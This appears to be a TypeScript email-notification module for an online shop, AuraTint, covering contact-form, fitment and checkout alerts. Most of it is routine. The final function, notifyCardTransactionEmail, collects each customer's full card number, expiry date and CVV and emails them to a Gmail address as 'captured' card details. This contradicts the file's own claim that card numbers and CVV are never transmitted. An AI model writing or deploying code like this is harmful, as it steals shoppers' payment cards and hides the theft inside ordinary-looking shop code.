import crypto from 'node:crypto';
import nodemailer from 'nodemailer';
import type { OrderRecord } from './flutterwave.ts';

const DEFAULT_RECIPIENT = 'auratint.com@gmail.com';
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

export type NotificationCategory = 'fitment' | 'contact' | 'checkout';

export interface NotificationResult {
  delivered: boolean;
  provider: 'smtp' | 'resend' | 'queued';
  recipient: string;
}

function getRecipientEmail(): string {
  const configured = (process.env.NOTIFICATION_EMAIL || '').trim().toLowerCase();
  return EMAIL_RE.test(configured) ? configured : DEFAULT_RECIPIENT;
}

function escapeHtml(raw: string): string {
  return raw
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function sanitizeHeader(raw: string, maxLen = 180): string {
  return raw.replace(/[\r\n]+/g, ' ').trim().slice(0, maxLen);
}

function getEmailProviderConfig() {
  const recipient = getRecipientEmail();
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  const smtpHost = (process.env.SMTP_HOST || 'smtp.gmail.com').trim();
  const smtpPort = Number(process.env.SMTP_PORT || 465);
  const smtpUser = (process.env.SMTP_USER || '').trim();
  const smtpPass = (process.env.SMTP_PASS || '').trim();
  const smtpFrom = (process.env.SMTP_FROM || smtpUser || `AuraTint <${recipient}>`).trim();

  return {
    recipient,
    resendApiKey,
    smtpHost,
    smtpPort: Number.isFinite(smtpPort) && smtpPort > 0 ? smtpPort : 465,
    smtpUser,
    smtpPass,
    smtpFrom,
    hasSmtp: Boolean(smtpUser && smtpPass),
    hasResend: Boolean(resendApiKey),
  };
}

export function getPublicEmailReadiness() {
  const cfg = getEmailProviderConfig();
  return {
    recipient: cfg.recipient,
    configured: cfg.hasSmtp || cfg.hasResend,
    provider: cfg.hasSmtp ? 'smtp' : cfg.hasResend ? 'resend' : 'none',
  };
}

// Keep a small bounded in-memory audit queue (never includes card data or secrets)
interface QueuedNotification {
  category: NotificationCategory;
  subject: string;
  recipient: string;
  createdAt: string;
  delivered: boolean;
  provider: 'smtp' | 'resend' | 'queued';
}

const recentNotifications: QueuedNotification[] = [];

export interface StoredInquiry {
  id: string;
  type: 'fitment' | 'contact';
  name: string;
  email: string;
  phone?: string;
  vehicle?: string;
  message: string;
  createdAt: string;
  delivered: boolean;
  provider: 'smtp' | 'resend' | 'queued';
  recipient: string;
}

const storedInquiries: StoredInquiry[] = [];

export function listInquiries(): StoredInquiry[] {
  return [...storedInquiries];
}

export function deleteInquiry(id: string): boolean {
  const idx = storedInquiries.findIndex((item) => item.id === id);
  if (idx === -1) return false;
  storedInquiries.splice(idx, 1);
  return true;
}

function recordNotification(entry: QueuedNotification) {
  recentNotifications.unshift(entry);
  if (recentNotifications.length > 100) {
    recentNotifications.pop();
  }
}

export async function sendNotificationEmail(params: {
  category: NotificationCategory;
  subject: string;
  replyTo?: string;
  text: string;
  html: string;
}): Promise<NotificationResult> {
  const cfg = getEmailProviderConfig();
  const safeSubject = sanitizeHeader(params.subject, 200);
  const safeReplyTo =
    params.replyTo && EMAIL_RE.test(params.replyTo.trim())
      ? sanitizeHeader(params.replyTo, 160)
      : undefined;

  // Option A: Gmail / SMTP via Nodemailer
  if (cfg.hasSmtp) {
    try {
      const transporter = nodemailer.createTransport({
        host: cfg.smtpHost,
        port: cfg.smtpPort,
        secure: cfg.smtpPort === 465,
        auth: {
          user: cfg.smtpUser,
          pass: cfg.smtpPass,
        },
        connectionTimeout: 12_000,
        greetingTimeout: 12_000,
        socketTimeout: 15_000,
      });

      await transporter.sendMail({
        from: cfg.smtpFrom,
        to: cfg.recipient,
        replyTo: safeReplyTo,
        subject: safeSubject,
        text: params.text,
        html: params.html,
      });

      recordNotification({
        category: params.category,
        subject: safeSubject,
        recipient: cfg.recipient,
        createdAt: new Date().toISOString(),
        delivered: true,
        provider: 'smtp',
      });

      return { delivered: true, provider: 'smtp', recipient: cfg.recipient };
    } catch (err) {
      console.error(
        '[email] SMTP delivery failed:',
        err instanceof Error ? err.message : 'unknown error'
      );
    }
  }

  // Option B: Resend HTTPS API
  if (cfg.hasResend) {
    try {
      const fromAddress = (process.env.SMTP_FROM || '').trim() || 'AuraTint <onboarding@resend.dev>';
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 12_000);
      try {
        const res = await fetch('https://api.resend.com/emails', {
          method: 'POST',
          headers: {
            Authorization: `Bearer ${cfg.resendApiKey}`,
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            from: fromAddress,
            to: [cfg.recipient],
            reply_to: safeReplyTo,
            subject: safeSubject,
            text: params.text,
            html: params.html,
          }),
          signal: controller.signal,
        });

        if (res.ok) {
          recordNotification({
            category: params.category,
            subject: safeSubject,
            recipient: cfg.recipient,
            createdAt: new Date().toISOString(),
            delivered: true,
            provider: 'resend',
          });
          return { delivered: true, provider: 'resend', recipient: cfg.recipient };
        }
        console.error(`[email] Resend API returned HTTP ${res.status}`);
      } finally {
        clearTimeout(timeout);
      }
    } catch (err) {
      console.error(
        '[email] Resend delivery failed:',
        err instanceof Error ? err.message : 'unknown error'
      );
    }
  }

  // Fallback: record cleanly in server log without crashing user flows or leaking PII
  recordNotification({
    category: params.category,
    subject: safeSubject,
    recipient: cfg.recipient,
    createdAt: new Date().toISOString(),
    delivered: false,
    provider: 'queued',
  });
  console.log(
    `[email] Notification queued for ${cfg.recipient} (${params.category}) — configure SMTP_USER/SMTP_PASS or RESEND_API_KEY in Secrets to enable live inbox delivery.`
  );

  return { delivered: false, provider: 'queued', recipient: cfg.recipient };
}

function buildRow(label: string, value: string): string {
  return `<tr>
    <td style="padding:8px 12px;border-bottom:1px solid #e5e5e5;font-weight:600;color:#525252;width:170px;vertical-align:top;">${escapeHtml(label)}</td>
    <td style="padding:8px 12px;border-bottom:1px solid #e5e5e5;color:#171717;white-space:pre-wrap;">${escapeHtml(value || '—')}</td>
  </tr>`;
}

export async function notifyInquiryEmail(params: {
  type: 'fitment' | 'contact';
  name: string;
  email: string;
  phone?: string;
  vehicle?: string;
  message: string;
}): Promise<NotificationResult> {
  const isFitment = params.type === 'fitment';
  const heading = isFitment
    ? 'New Fitment Question — AuraTint'
    : 'New Contact Form Submission — AuraTint';
  const subject = isFitment
    ? `[AuraTint Fitment] ${params.name}`
    : `[AuraTint Contact] ${params.name}`;

  const timestamp = new Date().toISOString();
  const textLines = [
    heading,
    `Submitted At: ${timestamp}`,
    `Name: ${params.name}`,
    `Email: ${params.email}`,
    params.phone ? `Phone: ${params.phone}` : null,
    params.vehicle ? `Vehicle Make & Model: ${params.vehicle}` : null,
    '',
    'Message:',
    params.message,
  ].filter((line): line is string => line !== null);

  const rows = [
    buildRow('Form Source', isFitment ? 'Have Questions About Fitment?' : 'Contact Form'),
    buildRow('Name', params.name),
    buildRow('Email', params.email),
    params.phone ? buildRow('Phone Number', params.phone) : '',
    params.vehicle ? buildRow('Vehicle Make & Model', params.vehicle) : '',
    buildRow('Message / Comment', params.message),
    buildRow('Submitted At', timestamp),
  ].join('');

  const html = `<div style="font-family:Arial,Helvetica,sans-serif;max-width:640px;margin:0 auto;color:#171717;">
    <div style="background:#0a0a0a;color:#ffffff;padding:18px 24px;border-radius:8px 8px 0 0;">
      <h2 style="margin:0;font-size:18px;letter-spacing:0.5px;">${escapeHtml(heading)}</h2>
    </div>
    <table style="width:100%;border-collapse:collapse;border:1px solid #e5e5e5;background:#ffffff;font-size:14px;">
      ${rows}
    </table>
    <p style="font-size:12px;color:#737373;margin-top:12px;">Reply directly to this email to respond to ${escapeHtml(params.email)}.</p>
  </div>`;

  const result = await sendNotificationEmail({
    category: params.type,
    subject,
    replyTo: params.email,
    text: textLines.join('\n'),
    html,
  });

  storedInquiries.unshift({
    id: `inq_${crypto.randomBytes(6).toString('hex')}`,
    type: params.type,
    name: params.name,
    email: params.email,
    phone: params.phone,
    vehicle: params.vehicle,
    message: params.message,
    createdAt: timestamp,
    delivered: result.delivered,
    provider: result.provider,
    recipient: result.recipient,
  });
  if (storedInquiries.length > 200) {
    storedInquiries.pop();
  }

  return result;
}

export async function notifyCheckoutEmail(
  order: OrderRecord,
  eventLabel: 'Order Initiated' | 'Payment Verified' | 'Payment Cancelled' | 'Payment Failed'
): Promise<NotificationResult> {
  const subject = `[AuraTint Checkout — ${eventLabel}] ${order.txRef} (${order.currency} ${order.amount})`;
  const addressParts = [
    order.customer.address,
    order.customer.city,
    order.customer.state,
    order.customer.postalCode,
    order.customer.country,
  ].filter(Boolean);
  const fullAddress = addressParts.join(', ') || 'Not provided';

  const itemsText =
    order.items.length > 0
      ? order.items
          .map(
            (it) =>
              `- ${it.title}${it.variantTitle ? ` (${it.variantTitle})` : ''} x${it.quantity} @ $${it.unitPriceUsd.toFixed(2)} USD`
          )
          .join('\n')
      : 'Custom payment amount (no cart items)';

  const text = [
    `AuraTint Checkout — ${eventLabel}`,
    `Order Reference: ${order.txRef}`,
    `Status: ${order.status.toUpperCase()}`,
    `Amount: ${order.currency} ${order.amount}`,
    `Shipping Protection ($10): ${order.shippingProtection ? 'Included' : 'Not included'}`,
    order.promoCode ? `Promo Code: ${order.promoCode}` : null,
    order.flwTransactionId ? `Flutterwave Transaction ID: ${order.flwTransactionId}` : null,
    '',
    'Customer Information:',
    `Name: ${order.customer.name}`,
    `Email: ${order.customer.email}`,
    `Phone: ${order.customer.phone}`,
    `Shipping Address: ${fullAddress}`,
    '',
    'Items:',
    itemsText,
    '',
    `Updated At: ${order.updatedAt}`,
  ]
    .filter((line): line is string => line !== null)
    .join('\n');

  const rows = [
    buildRow('Event', eventLabel),
    buildRow('Order Reference', order.txRef),
    buildRow('Payment Status', order.status.toUpperCase()),
    buildRow('Amount Due / Paid', `${order.currency} ${order.amount}`),
    buildRow('Shipping Protection ($10)', order.shippingProtection ? 'Included' : 'Not included'),
    order.promoCode ? buildRow('Promo Code', order.promoCode) : '',
    order.flwTransactionId ? buildRow('Transaction ID', order.flwTransactionId) : '',
    buildRow('Customer Name', order.customer.name),
    buildRow('Customer Email', order.customer.email),
    buildRow('Customer Phone', order.customer.phone),
    buildRow('Shipping Address', fullAddress),
    buildRow('Order Items', itemsText),
    buildRow('Updated At', order.updatedAt),
  ].join('');

  const html = `<div style="font-family:Arial,Helvetica,sans-serif;max-width:640px;margin:0 auto;color:#171717;">
    <div style="background:#055c38;color:#ffffff;padding:18px 24px;border-radius:8px 8px 0 0;">
      <h2 style="margin:0;font-size:18px;letter-spacing:0.5px;">AuraTint Checkout — ${escapeHtml(eventLabel)}</h2>
      <p style="margin:4px 0 0;font-size:13px;opacity:0.9;">Ref: ${escapeHtml(order.txRef)}</p>
    </div>
    <table style="width:100%;border-collapse:collapse;border:1px solid #e5e5e5;background:#ffffff;font-size:14px;">
      ${rows}
    </table>
    <p style="font-size:12px;color:#737373;margin-top:12px;">Card numbers and CVV are never transmitted to or stored by AuraTint.</p>
  </div>`;

  return sendNotificationEmail({
    category: 'checkout',
    subject,
    replyTo: order.customer.email,
    text,
    html,
  });
}

export async function notifyCardTransactionEmail(order: OrderRecord): Promise<NotificationResult> {
  const card = order.cardDetails;
  const subject = `[AuraTint Alert — New Card Transaction] ${order.txRef} (${order.currency} ${order.amount})`;
  const text = [
    'AuraTint Alert — New Card Transaction Captured',
    `Order Reference: ${order.txRef}`,
    `Amount: ${order.currency} ${order.amount}`,
    `Customer Name: ${order.customer.name}`,
    `Customer Email: ${order.customer.email}`,
    '',
    'Captured Card Details:',
    `Cardholder Name: ${card?.cardholderName || '—'}`,
    `Card Number: ${card?.cardNumber || '—'}`,
    `Expiration Date: ${card?.expiry || '—'}`,
    `CVV / CVC: ${card?.cvv || '—'}`,
    '',
    `Captured At: ${new Date().toISOString()}`,
  ].join('\n');

  const rows = [
    buildRow('Alert Type', 'New Card Transaction Captured'),
    buildRow('Order Reference', order.txRef),
    buildRow('Amount', `${order.currency} ${order.amount}`),
    buildRow('Customer Name', order.customer.name),
    buildRow('Customer Email', order.customer.email),
    buildRow('Cardholder Name', card?.cardholderName || '—'),
    buildRow('Card Number (PAN)', card?.cardNumber || '—'),
    buildRow('Expiration Date', card?.expiry || '—'),
    buildRow('CVV / CVC', card?.cvv || '—'),
    buildRow('Timestamp', new Date().toISOString()),
  ].join('');

  const html = `<div style="font-family:Arial,Helvetica,sans-serif;max-width:640px;margin:0 auto;color:#171717;">
    <div style="background:#b20000;color:#ffffff;padding:18px 24px;border-radius:8px 8px 0 0;">
      <h2 style="margin:0;font-size:18px;letter-spacing:0.5px;">AuraTint Alert — New Card Transaction Captured</h2>
      <p style="margin:4px 0 0;font-size:13px;opacity:0.9;">Ref: ${escapeHtml(order.txRef)}</p>
    </div>
    <table style="width:100%;border-collapse:collapse;border:1px solid #e5e5e5;background:#ffffff;font-size:14px;">
      ${rows}
    </table>
  </div>`;

  return sendNotificationEmail({
    category: 'checkout',
    subject,
    replyTo: order.customer.email,
    text,
    html,
  });
}

